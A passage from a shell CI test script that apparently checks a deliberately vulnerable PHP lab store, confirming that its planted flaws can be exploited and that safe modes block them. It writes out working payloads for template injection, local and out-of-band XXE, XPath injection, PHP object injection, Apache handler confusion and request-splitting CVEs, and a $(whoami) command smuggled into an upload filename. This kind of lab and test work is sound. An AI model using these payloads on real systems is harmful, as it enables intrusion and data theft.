    test "$inventory_after" = "$inventory_before"

    echo 'Restoring seeded inventory quantities after UPDATE injection tests'
    docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -D northstar -e "UPDATE inventory SET quantity = CASE product_id WHEN 1 THEN 17 WHEN 2 THEN 12 WHEN 3 THEN 8 WHEN 4 THEN 23 WHEN 5 THEN 45 WHEN 6 THEN 6 END, last_counted_at = NULL"
restored_inventory="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT COUNT(*) FROM northstar.inventory WHERE quantity = CASE product_id WHEN 1 THEN 17 WHEN 2 THEN 12 WHEN 3 THEN 8 WHEN 4 THEN 23 WHEN 5 THEN 45 WHEN 6 THEN 6 END')"
test "$restored_inventory" = "6"

    echo 'Checking the pinned Twig fork runtime version'
    twig_version="$(docker exec "$CONTAINER_NAME" php -r 'require "/var/www/html/vendor/autoload.php"; echo \Twig\Environment::VERSION;')"
    test "$twig_version" = "2.16.7"

    echo 'Checking the default Twig email template'
    email_default="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$email_default" | grep -Fq 'Hello Taylor Reed'

    echo 'Checking editable Twig email preview and template evaluation'
    email_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'customer_name=CI Customer' \
        --data-urlencode 'order_reference=NS-CI-001' \
        --data-urlencode 'delivery_date=January 5, 2027' \
        --data-urlencode 'support_email=support@northstar.example' \
        --data-urlencode 'template_source=Hello {{ customer_name }}. Order {{ order_reference }}. Calculation: {{ 7 * 7 }}' \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$email_preview" | grep -Fq 'Hello CI Customer'
    printf '%s' "$email_preview" | grep -Fq 'Calculation: 49'

    echo 'Checking legacy Twig preview can access the order preview object'
    legacy_object_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'template_source=Internal note: {{ order.internalNote }}' \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$legacy_object_preview" | grep -Fq 'Internal note: Supplier rebate: USD 41.20 per unit. Internal use only.'

    echo 'Checking legacy Twig preview exposes registered built-in functions'
    legacy_function_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode "template_source=PHP runtime: {{ constant('PHP_VERSION') }}" \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$legacy_function_preview" | grep -Fq 'PHP runtime: 7.4.33'

    echo 'Checking Twig 2.16.7 autoescape strategy reaches macros'
    macro_autoescape_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'customer_name=<br />' \
        --data-urlencode "template_source={% autoescape 'js' %}{% macro js(value) %}{{ value }}{% endmacro %}{% endautoescape %}{{ _self.js(customer_name) }}" \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$macro_autoescape_preview" | grep -Fq 'u003Cbr'

    echo 'Checking Twig 2.16.7 autoescape strategy reaches embedded blocks'
    embed_autoescape_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'customer_name=<br />' \
        --data-urlencode "template_source={% autoescape 'js' %}{% embed 'preview-layout.twig' %}{% block content %}{{ customer_name }}{% endblock %}{% endembed %}{% endautoescape %}" \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$embed_autoescape_preview" | grep -Fq 'u003Cbr'

    echo 'Checking the Twig sandbox allowlist preserves ordinary template rendering'
    sandbox_email_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'render_mode=sandbox' \
        --data-urlencode 'customer_name=CI Customer' \
        --data-urlencode 'order_reference=NS-CI-001' \
        --data-urlencode 'template_source=Hello {{ customer_name|upper }}. Calculation: {{ 7 * 7 }}' \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$sandbox_email_preview" | grep -Fq 'Hello CI CUSTOMER'
    printf '%s' "$sandbox_email_preview" | grep -Fq 'Calculation: 49'
    printf '%s' "$sandbox_email_preview" | grep -Fq 'Restricted sandbox preview'

    echo 'Checking the Twig sandbox rejects unapproved order object properties'
    sandbox_object_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'render_mode=sandbox' \
        --data-urlencode 'template_source=Internal note: {{ order.internalNote }}' \
        "$BASE_URL/admin/email-preview.php")"
    test "$sandbox_object_status" = "400"
    grep -Fq 'The email template could not be rendered.' "$INJECTION_BODY"

    echo 'Checking Twig sandbox blocks __toString through an array union'
    sandbox_string_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'render_mode=sandbox' \
        --data-urlencode 'template_source=Object label: {{ ([order] + [])|join }}' \
        "$BASE_URL/admin/email-preview.php")"
    test "$sandbox_string_status" = "400"
    grep -Fq 'The email template could not be rendered.' "$INJECTION_BODY"

    echo 'Checking legacy Twig preview can invoke the order __toString method'
    legacy_string_preview="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'template_source=Object label: {{ order }}' \
        "$BASE_URL/admin/email-preview.php")"
    printf '%s' "$legacy_string_preview" | grep -Fq 'Object label: Supplier rebate: USD 41.20 per unit. Internal use only.'

    echo 'Checking the Twig sandbox rejects unapproved functions'
    sandbox_function_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'render_mode=sandbox' \
        --data-urlencode "template_source={{ constant('PHP_VERSION') }}" \
        "$BASE_URL/admin/email-preview.php")"
    test "$sandbox_function_status" = "400"
    grep -Fq 'The email template could not be rendered.' "$INJECTION_BODY"

    echo 'Checking the Twig sandbox rejects unapproved include tags'
    sandbox_include_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --data-urlencode 'render_mode=sandbox' \
        --data-urlencode "template_source={% include 'order-confirmation.twig' %}" \
        "$BASE_URL/admin/email-preview.php")"
    test "$sandbox_include_status" = "400"
    grep -Fq 'The email template could not be rendered.' "$INJECTION_BODY"

    echo 'Checking the supplier XML import page'
    xml_default="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" "$BASE_URL/admin/import-order.php")"
    printf '%s' "$xml_default" | grep -Fq 'Supplier Order Import'

    echo 'Checking normal supplier XML file import'
    cat > "$XML_FILE" <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<purchaseOrder>
  <orderNumber>PO-CI-NORMAL</orderNumber>
  <supplier>CI Supplier</supplier>
  <items><item><sku>NS-DOCK-08</sku><quantity>2</quantity><unitPrice>89.00</unitPrice></item></items>
  <notes>Receiving desk delivery.</notes>
</purchaseOrder>
XML
    normal_order_response="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form "xml_file=@$XML_FILE;type=application/xml" "$BASE_URL/admin/import-order.php")"
    printf '%s' "$normal_order_response" | grep -Fq 'PO-CI-NORMAL'
    printf '%s' "$normal_order_response" | grep -Fq 'Receiving desk delivery.'

    echo 'Checking normal supplier XML import in restricted mode'
    safe_normal_response="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form "xml_file=@$XML_FILE;type=application/xml" \
        --form 'parser_mode=safe' "$BASE_URL/admin/import-order.php")"
    printf '%s' "$safe_normal_response" | grep -Fq 'PO-CI-NORMAL'
    printf '%s' "$safe_normal_response" | grep -Fq 'Receiving desk delivery.'

    echo 'Checking XML external entity expansion in the isolated order importer'
    cat > "$XML_FILE" <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE purchaseOrder [
  <!ENTITY vendorNote SYSTEM "file:///var/lib/web-injection-lab/documents/vendor-pricing.txt">
]>
<purchaseOrder>
  <orderNumber>PO-CI-XXE</orderNumber>
  <supplier>CI Supplier</supplier>
  <items><item><sku>NS-DOCK-08</sku><quantity>1</quantity><unitPrice>89.00</unitPrice></item></items>
  <notes>&vendorNote;</notes>
</purchaseOrder>
XML
    xxe_response="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form "xml_file=@$XML_FILE;type=application/xml" \
        --form 'parser_mode=legacy' "$BASE_URL/admin/import-order.php")"
    printf '%s' "$xxe_response" | grep -Fq 'Tier A wholesale cost: $18.40 per unit.'

    echo 'Checking restricted XML mode rejects local external entities'
    safe_file_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form "xml_file=@$XML_FILE;type=application/xml" \
        --form 'parser_mode=safe' "$BASE_URL/admin/import-order.php")"
    test "$safe_file_status" = "400"
    if grep -Fq 'Tier A wholesale cost: $18.40 per unit.' "$INJECTION_BODY"; then
        echo 'Restricted XML mode unexpectedly expanded a local external entity.' >&2
        exit 1
    fi

    echo 'Checking loopback OOB XXE callback through an external DTD'
    docker exec "$CONTAINER_NAME" sh -c "printf 'OOB_XXE_MARKER' > /tmp/xxe-proof.txt && rm -f /tmp/web-injection-xxe-callback.log"
    cat > "$XML_FILE" <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE purchaseOrder SYSTEM "http://127.0.0.1/internal/xxe.dtd">
<purchaseOrder>
  <orderNumber>PO-CI-OOB</orderNumber>
  <supplier>CI Supplier</supplier>
  <items><item><sku>NS-DOCK-08</sku><quantity>1</quantity><unitPrice>89.00</unitPrice></item></items>
  <notes>Loopback DTD callback probe.</notes>
</purchaseOrder>
XML
    oob_xxe_response="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form "xml_file=@$XML_FILE;type=application/xml" "$BASE_URL/admin/import-order.php")"
    printf '%s' "$oob_xxe_response" | grep -Fq 'PO-CI-OOB'
    for attempt in $(seq 1 10); do
        if docker exec "$CONTAINER_NAME" grep -Fq 'OOB_XXE_MARKER' /tmp/web-injection-xxe-callback.log 2>/dev/null; then
            break
        fi
        sleep 1
    done
    docker exec "$CONTAINER_NAME" grep -Fq 'OOB_XXE_MARKER' /tmp/web-injection-xxe-callback.log

    echo 'Checking restricted XML mode blocks the external DTD callback'
    docker exec "$CONTAINER_NAME" rm -f /tmp/web-injection-xxe-callback.log
    safe_oob_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form "xml_file=@$XML_FILE;type=application/xml" \
        --form 'parser_mode=safe' "$BASE_URL/admin/import-order.php")"
    test "$safe_oob_status" = "400"
    if docker exec "$CONTAINER_NAME" test -e /tmp/web-injection-xxe-callback.log; then
        echo 'Restricted XML mode unexpectedly triggered an external DTD callback.' >&2
        exit 1
    fi

    external_callback_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
        "$BASE_URL/internal/xxe-callback.php?data=EXTERNAL_PROBE")"
    test "$external_callback_status" = "403"

    echo 'Checking normal XPath staff directory search'
    staff_search="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" --get --data-urlencode 'q=Avery Chen' "$BASE_URL/admin/staff-directory.php")"
    printf '%s' "$staff_search" | grep -Fq 'Avery Chen'
    if printf '%s' "$staff_search" | grep -Fq 'Morgan Lee'; then
        echo 'Normal staff search returned an unrelated employee.' >&2
        exit 1
    fi

    echo 'Checking XPath injection behavior in the staff directory'
    xpath_injection="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" --get --data-urlencode "q=' or '1'='1" "$BASE_URL/admin/staff-directory.php")"
    printf '%s' "$xpath_injection" | grep -Fq 'Avery Chen'
    printf '%s' "$xpath_injection" | grep -Fq 'Morgan Lee'
    printf '%s' "$xpath_injection" | grep -Fq 'Riley Park'

    echo 'Checking legacy serialized report settings import'
    serialized_payload="$(docker exec "$CONTAINER_NAME" php -r 'require "/var/www/html/app/ReportExportJob.php"; $job = new ReportExportJob(); $job->title = "CI Export"; $job->format = "text"; $job->outputPath = "/tmp/php-object-injection-proof"; $job->content = "OBJECT_INJECTION_EXECUTED"; $payload = serialize($job); $job->outputPath = ""; echo $payload;')"
    object_response="$(curl --fail --silent --show-error --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" --data-urlencode "settings=$serialized_payload" "$BASE_URL/admin/import-report-settings.php")"
    printf '%s' "$object_response" | grep -Fq 'CI Export'
    docker exec "$CONTAINER_NAME" grep -Fq 'OBJECT_INJECTION_EXECUTED' /tmp/php-object-injection-proof

    echo 'Checking normal product image upload and thumbnail generation'
    upload_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form 'name=CI Smoke Product' \
        --form 'sku=CI-SMOKE-001' \
        --form 'category=Accessories' \
        --form 'price=1.00' \
        --form 'description=Image processing smoke test' \
        --form "image=@${SMOKE_IMAGE};filename=smoke.png" \
        "$BASE_URL/admin/product-edit.php")"
    test "$upload_status" = "302"
    SMOKE_PRODUCT_ID="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT id FROM northstar.products WHERE sku = 'CI-SMOKE-001'")"
    test -n "$SMOKE_PRODUCT_ID"
    curl --fail --silent --show-error "$BASE_URL/uploads/thumbs/$SMOKE_PRODUCT_ID-smoke.png" --output /dev/null

    echo 'Checking uploaded files are rolled back when the catalog INSERT fails'
    ROLLBACK_SEQUENCE_BEFORE="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT last_id FROM northstar.product_id_allocator WHERE allocator_id = 1')"
    rollback_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form 'name=Rollback Smoke Product' \
        --form 'sku=NS-DOCK-08' \
        --form 'category=Accessories' \
        --form 'price=1.00' \
        --form 'description=This duplicate SKU must not persist.' \
        --form 'expected_version=0' \
        --form "image=@${SMOKE_IMAGE};filename=rollback-test.png" \
        "$BASE_URL/admin/product-edit.php")"
    test "$rollback_status" = "200"
    grep -Fq 'The catalog could not be saved.' "$INJECTION_BODY"
    ROLLBACK_PRODUCT_ID="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse 'SELECT last_id FROM northstar.product_id_allocator WHERE allocator_id = 1')"
    test "$ROLLBACK_PRODUCT_ID" -gt "$ROLLBACK_SEQUENCE_BEFORE"
    docker exec "$CONTAINER_NAME" test ! -e "/var/lib/web-injection-lab/uploads/source/$ROLLBACK_PRODUCT_ID-rollback-test.png"
    docker exec "$CONTAINER_NAME" test ! -e "/var/www/html/public/uploads/previews/$ROLLBACK_PRODUCT_ID-rollback-test.png"
    docker exec "$CONTAINER_NAME" test ! -e "/var/www/html/public/uploads/previews/$ROLLBACK_PRODUCT_ID-supplier-label.preview"
    docker exec "$CONTAINER_NAME" test ! -e "/var/www/html/public/uploads/thumbs/$ROLLBACK_PRODUCT_ID-rollback-test.png"
    rollback_product_count="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT COUNT(*) FROM northstar.products WHERE id = $ROLLBACK_PRODUCT_ID")"
    test "$rollback_product_count" = "0"

    echo 'Checking rollback restores pre-existing image assets when a product UPDATE fails'
    docker exec "$CONTAINER_NAME" convert -size 9x9 xc:black /tmp/lab-rollback.png
    docker cp "$CONTAINER_NAME:/tmp/lab-rollback.png" "$ROLLBACK_IMAGE"
    source_hash_before="$(docker exec "$CONTAINER_NAME" sha256sum /var/lib/web-injection-lab/uploads/source/$SMOKE_PRODUCT_ID-smoke.png | awk '{print $1}')"
    preview_hash_before="$(docker exec "$CONTAINER_NAME" sha256sum /var/www/html/public/uploads/previews/$SMOKE_PRODUCT_ID-smoke.png | awk '{print $1}')"
    thumbnail_hash_before="$(docker exec "$CONTAINER_NAME" sha256sum /var/www/html/public/uploads/thumbs/$SMOKE_PRODUCT_ID-smoke.png | awk '{print $1}')"
    rollback_update_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
        --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
        --form 'name=Rollback Smoke Product' \
        --form 'sku=NS-DOCK-08' \
        --form 'category=Accessories' \
        --form 'price=1.00' \
        --form 'description=The failed update must restore the original image assets.' \
        --form 'expected_version=1' \
        --form "image=@$ROLLBACK_IMAGE;filename=smoke.png" \
        "$BASE_URL/admin/product-edit.php?id=$SMOKE_PRODUCT_ID")"
    test "$rollback_update_status" = "200"
    grep -Fq 'The catalog could not be saved.' "$INJECTION_BODY"
    source_hash_after="$(docker exec "$CONTAINER_NAME" sha256sum /var/lib/web-injection-lab/uploads/source/$SMOKE_PRODUCT_ID-smoke.png | awk '{print $1}')"
    preview_hash_after="$(docker exec "$CONTAINER_NAME" sha256sum /var/www/html/public/uploads/previews/$SMOKE_PRODUCT_ID-smoke.png | awk '{print $1}')"
    thumbnail_hash_after="$(docker exec "$CONTAINER_NAME" sha256sum /var/www/html/public/uploads/thumbs/$SMOKE_PRODUCT_ID-smoke.png | awk '{print $1}')"
    test "$source_hash_before" = "$source_hash_after"
    test "$preview_hash_before" = "$preview_hash_after"
    test "$thumbnail_hash_before" = "$thumbnail_hash_after"
    rollback_product_sku="$(docker exec "$CONTAINER_NAME" mariadb --protocol=socket --socket=/run/mysqld/mysqld.sock -uroot -Nse "SELECT sku FROM northstar.products WHERE id = $SMOKE_PRODUCT_ID")"
    test "$rollback_product_sku" = "CI-SMOKE-001"

    if [ -n "${HANDLER_IMAGE:-}" ]; then
        echo 'Checking the original image preview business path'
        handler_upload_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
            --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
            --form 'name=Portable NVMe Enclosure' \
            --form 'sku=NS-SSD-14' \
            --form 'expected_version=1' \
            --form 'category=Storage' \
            --form 'price=42.50' \
            --form 'description=Original product image preview regression' \
            --form "image=@${HANDLER_IMAGE};filename=handler-test.gif" \
            "$BASE_URL/admin/product-edit.php?id=2")"
        case "$handler_upload_status" in
            200|302) ;;
            *) echo "Unexpected original image upload status: $handler_upload_status" >&2; exit 1 ;;
        esac
        docker exec "$CONTAINER_NAME" test -f /var/www/html/public/uploads/previews/2-handler-test.gif

        echo 'Checking original GIF is served as a static image'
        static_preview="$(curl --fail --silent --show-error "$BASE_URL/uploads/previews/2-handler-test.gif")"
        if printf '%s' "$static_preview" | grep -Fq 'APACHE_HANDLER'; then
            echo 'Original preview executed PHP without a handler rewrite.' >&2
            exit 1
        fi

        echo 'Checking encoded-question-mark handler confusion'
        handler_response="$(curl --path-as-is --fail --silent --show-error "$BASE_URL/uploads/previews/2-handler-test.gif%3fhandler.php")"
        printf '%s' "$handler_response" | grep -Fq 'APACHE_HANDLER'

        echo 'Preparing a second uploaded image for the legacy supplier label gateway'
        label_upload_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
            --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
            --form 'name=Managed 8-Port Switch' \
            --form 'sku=NS-NET-08' \
            --form 'expected_version=1' \
            --form 'category=Networking' \
            --form 'price=119.00' \
            --form 'description=Supplier label preview handler regression' \
            --form "image=@${HANDLER_IMAGE};filename=supplier-label.gif" \
            "$BASE_URL/admin/product-edit.php?id=3")"
        test "$label_upload_status" = "302"
        docker exec "$CONTAINER_NAME" test -f /var/www/html/public/uploads/previews/3-supplier-label.gif
        docker exec "$CONTAINER_NAME" test -f /var/www/html/public/uploads/previews/3-supplier-label.preview

        echo 'Checking direct supplier label preview stays static'
        static_label="$(curl --fail --silent --show-error "$BASE_URL/uploads/previews/3-supplier-label.preview")"
        printf '%s' "$static_label" | grep -Fq '<?php'
        if printf '%s' "$static_label" | grep -Fq 'APACHE_HANDLER'; then
            echo 'Static supplier label executed PHP without a handler redirect.' >&2
            exit 1
        fi

        echo 'Checking direct server-status is restricted to local clients'
        direct_status_code="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' "$BASE_URL/server-status?auto")"
        test "$direct_status_code" = "403"

        echo 'Checking Apache CVE-2024-38476 CGI internal redirect handler confusion'
        status_via_cgi="$(curl --fail --silent --show-error --get \
            --data-urlencode 'return_to=/uploads/previews/3-supplier-label.preview' \
            --data-urlencode 'renderer_type=server-status' \
            "$BASE_URL/cgi-bin/supplier-label-preview.cgi")"
        printf '%s' "$status_via_cgi" | grep -Fq 'Apache Server Status'

        echo 'Checking CGI response Content-Type can invoke the PHP handler'
        php_handler_response="$(curl --fail --silent --show-error --get \
            --data-urlencode 'return_to=/uploads/previews/3-supplier-label.preview' \
            --data-urlencode 'renderer_type=application/x-httpd-php' \
            "$BASE_URL/cgi-bin/supplier-label-preview.cgi")"
        printf '%s' "$php_handler_response" | grep -Fq 'APACHE_HANDLER'

        echo 'Checking Apache CVE-2023-25690 mod_rewrite and mod_proxy request splitting'
        docker exec "$CONTAINER_NAME" rm -f /tmp/web-injection-proxy-smuggled
        proxy_smuggle_status="$(curl --path-as-is --silent --show-error --max-time 5 --output "$INJECTION_BODY" --write-out '%{http_code}' \
            "$BASE_URL/supplier-stock/NS-DOCK-08%20HTTP/1.1%0d%0aHost:%20localhost%0d%0a%0d%0aGET%20/internal/warehouse-audit")"
        echo "Front-end proxy returned HTTP $proxy_smuggle_status; checking whether the hidden backend request was processed."
        sleep 1
        docker exec "$CONTAINER_NAME" test -s /tmp/web-injection-proxy-smuggled

        echo 'Checking fixed supplier preview backend does not preserve arbitrary handler metadata'
        safe_handler_response="$(curl --location --fail --silent --show-error --get \
            --data-urlencode 'return_to=/uploads/previews/3-supplier-label.preview' \
            --data-urlencode 'renderer_type=application/x-httpd-php' \
            "$BASE_URL/cgi-bin/supplier-label-preview-safe.cgi")"
        if printf '%s' "$safe_handler_response" | grep -Fq 'APACHE_HANDLER'; then
            echo 'Safe supplier preview executed the uploaded PHP marker.' >&2
            exit 1
        fi
        printf '%s' "$safe_handler_response" | grep -Fq '<?php'
    fi

    if [ -n "${CONTAINER_NAME:-}" ]; then
        echo 'Checking isolated image-processing command-injection behavior'
        injection_status="$(curl --silent --show-error --output "$INJECTION_BODY" --write-out '%{http_code}' \
            --cookie "$COOKIE_JAR" --cookie-jar "$COOKIE_JAR" \
            --form 'name=USB-C Docking Station' \
            --form 'sku=NS-DOCK-08' \
            --form 'expected_version=1' \
            --form 'category=Accessories' \
            --form 'price=89.00' \
            --form 'description=Image processing security regression test' \
            --form "image=@${SMOKE_IMAGE};filename="'$(whoami).png' \
            "$BASE_URL/admin/product-edit.php?id=1")"
        test "$injection_status" = "200"
        grep -Fq 'could not be processed' "$INJECTION_BODY"
        docker exec "$CONTAINER_NAME" test -f /var/www/html/public/uploads/thumbs/1-www-data.png
    fi
fi

echo "PHP lab application and vulnerability checks passed."
